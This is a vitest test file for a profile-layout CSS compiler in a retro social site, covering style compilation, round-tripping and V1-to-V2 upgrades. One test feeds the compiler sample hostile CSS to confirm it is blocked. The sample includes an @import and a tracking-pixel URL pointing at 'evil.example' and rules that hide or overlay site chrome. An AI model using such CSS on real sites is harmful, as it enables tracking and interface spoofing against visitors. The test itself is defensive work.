import { describe, expect, it } from "vitest";
import {
  createDefaultProfileLayoutDocumentV2,
  upgradeProfileDocumentToV2,
  createDefaultProfileLayoutDocument,
} from "@retro-social/shared";
import { compileCanonicalModuleCss, generateCanonicalModuleCss } from "./module-css-compiler.js";

describe("Phase 9.5 Extension — Canonical Module CSS Compiler & Bidirectional Sync", () => {
  it("compiles independent styles for two instances of the same module type with zero raw CSS injection", () => {
    const css = `
      [data-ps-module="gal_illustrations"] {
        background-color: #fff7fd;
        border-color: #c026d3;
        border-style: ridge;
        border-width: 2px;
        border-radius: 8px;
        font-family: "georgia";
      }
      [data-ps-module="gal_illustrations"] .ps-part-header {
        background-color: #86198f;
        color: #ffffff;
      }
      [data-ps-module="gal_illustrations"] .ps-part-thumb:hover {
        border-color: #f472b6;
        transform: translateY(-2px);
      }
      [data-ps-module="gal_sketches"] {
        background-color: #f0fdfa;
        border-color: #0f766e;
        border-style: dashed;
        border-width: 1px;
      }
      [data-ps-module="gal_sketches"] .ps-part-header {
        background-color: #0f766e;
        color: #ffffff;
      }
    `;

    const validIds = new Set(["gal_illustrations", "gal_sketches"]);
    const res = compileCanonicalModuleCss(css, validIds);

    expect(res.rejectedDeclarationCount).toBe(0);
    expect(res.compiledStylesByInstance["gal_illustrations"]?.root?.backgroundColor).toBe(
      "#fff7fd",
    );
    expect(res.compiledStylesByInstance["gal_illustrations"]?.root?.fontFamily).toBe("georgia");
    expect(res.compiledStylesByInstance["gal_illustrations"]?.header?.backgroundColor).toBe(
      "#86198f",
    );
    expect(res.compiledStylesByInstance["gal_illustrations"]?.thumb?.hoverTransform).toBe("lift");
    expect(res.compiledStylesByInstance["gal_sketches"]?.root?.backgroundColor).toBe("#f0fdfa");
    expect(res.compiledStylesByInstance["gal_sketches"]?.header?.backgroundColor).toBe("#0f766e");
  });

  it("blocks adversarial host chrome overrides, position:fixed, display:none, opacity:0, and external URLs", () => {
    const hostileCss = `
      @import url("https://evil.example/exfil.css");
      .retro-header, .retro-nav-classic, [data-protected-host-panel="true"] {
        display: none !important;
      }
      [data-ps-module="mod_blurbs"] {
        position: fixed;
        z-index: 999999;
        opacity: 0;
        background-image: url("https://evil.example/pixel.gif");
        color: #111111;
      }
    `;

    const res = compileCanonicalModuleCss(hostileCss, new Set(["mod_blurbs"]));

    expect(res.diagnostics.some((d) => d.code === "CSS_ATRULE_BLOCKED_ON_HOST")).toBe(true);
    expect(res.diagnostics.some((d) => d.code === "HOST_CHROME_SELECTOR_BLOCKED")).toBe(true);
    expect(res.rejectedDeclarationCount).toBeGreaterThanOrEqual(4);
    expect(res.compiledStylesByInstance["mod_blurbs"]?.root?.color).toBe("#111111");
    expect(res.compiledStylesByInstance["mod_blurbs"]?.root?.opacity).toBeUndefined();
    expect(res.compiledStylesByInstance["mod_blurbs"]?.root?.backgroundGradient).toBeUndefined();
  });

  it("round-trips visual styles -> canonical CSS -> compiled host tokens losslessly", () => {
    const doc = createDefaultProfileLayoutDocumentV2();
    const blurbs = doc.modules.find((m) => m.instanceId === "mod_blurbs")!;
    blurbs.styles.root = {
      backgroundColor: "#fdf8ff",
      borderColor: "#7c3aed",
      borderStyle: "solid",
      borderWidthPx: 2,
      borderRadiusPx: 6,
      fontFamily: "trebuchet_ms",
      fontSizePx: 14,
    };
    blurbs.styles.header = {
      backgroundColor: "#5b21b6",
      color: "#ffffff",
    };

    const generated = generateCanonicalModuleCss(doc);
    const compiled = compileCanonicalModuleCss(
      generated,
      new Set(doc.modules.map((m) => m.instanceId)),
    );

    expect(compiled.rejectedDeclarationCount).toBe(0);
    expect(compiled.compiledStylesByInstance["mod_blurbs"]?.root).toEqual(blurbs.styles.root);
    expect(compiled.compiledStylesByInstance["mod_blurbs"]?.header).toEqual(blurbs.styles.header);
  });

  it("upgrades ProfileLayoutDocumentV1 to V2 without losing theme or section style overrides", () => {
    const v1 = createDefaultProfileLayoutDocument();
    v1.theme.pageBackgroundColor = "#241338";
    v1.sections[0]!.style = {
      backgroundColor: "#fff7fd",
      headerBackgroundColor: "#86198f",
      headerTextColor: "#ffffff",
      borderColor: "#c026d3",
    };

    const v2 = upgradeProfileDocumentToV2(v1);
    expect(v2.schemaVersion).toBe(2);
    expect(v2.theme.pageBackgroundColor).toBe("#241338");
    const blurbs = v2.modules.find((m) => m.type === "blurbs");
    expect(blurbs?.styles.root?.backgroundColor).toBe("#fff7fd");
    expect(blurbs?.styles.header?.backgroundColor).toBe("#86198f");
  });
});
